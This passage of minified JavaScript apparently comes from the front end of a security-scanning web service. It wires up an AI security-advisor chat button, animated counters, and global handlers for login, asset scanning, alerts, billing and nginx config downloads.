.ai-advisor-fab');p||(p=document.querySelector('button[aria-label*="安全顾问" i], button[aria-label*="AI" i]')),p?p.click():typeof toggleAiChat=="function"?toggleAiChat():typeof openAiAdvisor=="function"&&openAiAdvisor()}});function h(){document.querySelectorAll(".counter[data-count]").forEach(function(p){let v=parseInt(p.getAttribute("data-count"),10),m=p.getAttribute("data-suffix")||"",f=1200,y=0,b=null;function k(x){b||(b=x);let z=Math.min((x-b)/f,1),C=1-Math.pow(1-z,3),R=Math.floor(y+(v-y)*C);p.textContent=R+m,z<1&&requestAnimationFrame(k)}requestAnimationFrame(k)})}document.querySelector(".counter[data-count]")&&setTimeout(h,300),window.navigateTo=Dt,window.toggleAIChat=Gl,window.sendAIMessage=Rr,window.askAIQuick=ed,window.analyzeFixer=nd,window.loadSampleConfig=td,window.clearFixer=id,window.doLogin=zn,window.doRegister=Jt,window.doLogout=Br,window.refreshAuthChallenge=Rl,window.copyApiToken=Pl,window.doResetPassword=Fl,window.toggleAuthForm=Lr,window.showProfileTab=pd,window.markAllAlertsRead=md,window.toggleSetting=ud,window.saveNotificationSettings=yd,window.toggleApiKeyVisibility=xd,window.saveAIConfig=fd,window.clearAIConfig=gd,window.loadCreditsUsage=Zi,window.updateUserCredits=Ne,window.scanAsset=Vl,window.extractError=vt,window.friendlyError=sn,window.showToast=ne,window.isLoggedIn=$e,window.toggleAISetting=vd,window.editAsset=Zl,window.deleteAsset=Xl,window.createMonitor=Dl,window.aiSend=Mr,window.aiAsk=Or,window.createTeam=Wl,window.markAlertRead=hd,window.loadEvolution=xi;try{rl()}catch(c){console.warn("initBillingPage error:",c)}document.body.addEventListener("click",function(c){c.target.closest('[data-action="add-asset"]')&&(c.preventDefault(),qo())})});typeof window<"u"&&(window.downloadNginxConf=od,window.downloadRepairReport=ld);typeof window<"u"&&(window.copyText=dd,window.submitFindingFeedback=$l);
